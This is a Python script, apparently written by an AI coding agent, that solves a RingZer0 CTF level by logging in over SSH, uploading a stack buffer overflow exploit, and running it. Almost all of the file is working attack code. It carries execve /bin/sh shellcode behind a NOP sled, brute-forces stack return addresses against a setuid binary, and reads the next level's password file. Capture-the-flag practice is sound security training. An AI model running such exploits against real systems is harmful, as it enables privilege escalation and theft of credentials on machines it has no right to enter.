#!/usr/bin/env python3
import os
import sys
import time

import paramiko

HOST = "challenges.ringzer0ctf.com"
PORT = 10080
NONCE = os.environ.get("VERIFY_NONCE", "manual")

REMOTE = r'''#!/usr/bin/python2
import re, struct, subprocess, sys, time

OFFSET = 1036
# execve /bin/sh shellcode, then commands are sent on stdin. Avoids guessing
# where a ret2libc command string lives after Python/Popen reshapes argv.
SC = (
    "\xeb\x1f\x5e\x89\x76\x08\x31\xc0\x88\x46\x07\x89\x46\x0c"
    "\xb0\x0b\x89\xf3\x8d\x4e\x08\x8d\x56\x0c\xcd\x80\x31\xdb"
    "\x89\xd8\x40\xcd\x80\xe8\xdc\xff\xff\xff/bin/sh"
)

def p32(x):
    return struct.pack("<I", x)

def make(ret):
    payload = "\x90" * (OFFSET - len(SC)) + SC + p32(ret)
    if "\x00" in payload or "\x0a" in payload:
        return None
    return payload

def run(payload):
    p = subprocess.Popen(
        ["/levels/level1", payload],
        stdin=subprocess.PIPE,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
    )
    try:
        out, err = p.communicate("cat /home/level2/.pass\nexit\n", timeout=0.8)
    except TypeError:
        # Python 2 lacks subprocess timeout.
        try:
            p.stdin.write("cat /home/level2/.pass\nexit\n")
            p.stdin.flush()
        except IOError:
            pass
        t = time.time()
        while p.poll() is None and time.time() - t < 0.8:
            time.sleep(0.01)
        if p.poll() is None:
            try:
                p.kill()
            except Exception:
                pass
        out, err = p.communicate()
    return out + "\n" + err

addrs = []
for start, end in [
    (0xbfffffff, 0xbfffe000),
    (0xbfffe000, 0xbfffc000),
    (0xbfffc000, 0xbfffa000),
    (0xbfffa000, 0xbfff8000),
    (0xbfff8000, 0xbfff0000),
]:
    a = start
    while a >= end:
        addrs.append(a)
        a -= 4

for i, ret in enumerate(addrs):
    payload = make(ret)
    if payload is None:
        continue
    text = run(payload)
    m = re.search(r"FLAG-[A-Za-z0-9_{}()@!#$%^&*+=:;,.?/|~`'\x22<>\\\[\]-]+", text)
    if m:
        print("FOUND_RET=%#x" % ret)
        print("FLAG=%s" % m.group(0))
        sys.exit(0)
    # The challenge password may not include FLAG- in older deployments.
    m = re.search(r"(?m)^([A-Za-z0-9]{20,40})\s*$", text)
    if m:
        print("FOUND_RET=%#x" % ret)
        print("PASSWORD=%s" % m.group(1))
        sys.exit(0)
    if i % 2048 == 0:
        print("PROGRESS %d ret=%#x" % (i, ret))
        sys.stdout.flush()

print("NO_PASSWORD tried=%d" % len(addrs))
sys.exit(1)
'''


def main():
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(HOST, port=PORT, username="level1", password="level1", timeout=12)
    path = "/tmp/codex_l1sc_%d.py" % int(time.time())
    cmd = "cat > %s <<'PY'\n%s\nPY\n/usr/bin/python2 %s; rc=$?; rm -f %s; exit $rc" % (
        path,
        REMOTE,
        path,
        path,
    )
    stdin, stdout, stderr = c.exec_command(cmd, timeout=180)
    out = stdout.read().decode("latin-1", "replace")
    err = stderr.read().decode("latin-1", "replace")
    rc = stdout.channel.recv_exit_status()
    print("NONCE:%s" % NONCE)
    print(out, end="" if out.endswith("\n") else "\n")
    if err:
        print("STDERR:")
        print(err, end="" if err.endswith("\n") else "\n")
    print("RC:%d" % rc)
    c.close()
    return rc


if __name__ == "__main__":
    sys.exit(main())
